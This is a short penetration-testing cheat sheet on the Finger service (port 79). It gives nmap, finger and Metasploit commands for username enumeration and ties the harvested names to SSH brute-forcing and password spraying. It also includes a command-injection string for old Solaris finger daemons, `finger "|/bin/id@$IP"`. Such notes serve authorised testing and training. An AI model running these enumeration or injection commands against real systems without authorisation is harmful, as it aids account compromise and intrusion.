---
tags: [service]
---
# 79 - Finger

> An old user-lookup service. Its whole purpose is telling strangers who has an account — free username
> enumeration, and on old Solaris a command-injection bug.
> Related: [[Service Enumeration Methodology]] · [[Password Attacks MOC]] · [[22 - SSH]]

## What it is
The finger protocol reports info about system users — login names, real names, home dirs, whether they're
logged in, last login. It was built to be queried anonymously, which today just means **free username
enumeration** on a box (usually Unix). Any user you confirm here feeds SSH/brute/spray.

## First moves
```bash
nmap -p79 -sV --script "finger" $IP
finger @$IP                 # who is currently logged in
finger root@$IP             # info on a specific user (valid vs unknown reply differs)
finger user@$IP
```

## Enumerate users at scale
Confirm a wordlist of usernames against it:
```bash
# Metasploit:  auxiliary/scanner/finger/finger_users   (set RHOSTS, USERS_FILE)
# Or the standalone tool:
finger-user-enum.pl -U /usr/share/seclists/Usernames/Names/names.txt -t $IP
```
Every valid name → [[Password Attacks MOC]]. Combined with an open [[22 - SSH]], a confirmed user + weak password
is a straight foothold.

## Solaris command injection  #rabbit-hole
Old Solaris finger daemons let you pass extra query fields that get executed. Classic tricks:
```bash
finger "|/bin/id@$IP"
finger "a b c d e f g h@$IP"     # forces verbose listing of all users
```
Rare, but worth one try on an ancient host.

## Pitfalls
- Dismissing it as harmless — it exists *only* to leak users, which is exactly what you want early.
- Not feeding the harvested names straight into SSH/SMTP/AD user lists.
- Expecting RCE — on modern systems finger is enumeration only; treat the Solaris injection as a long shot.
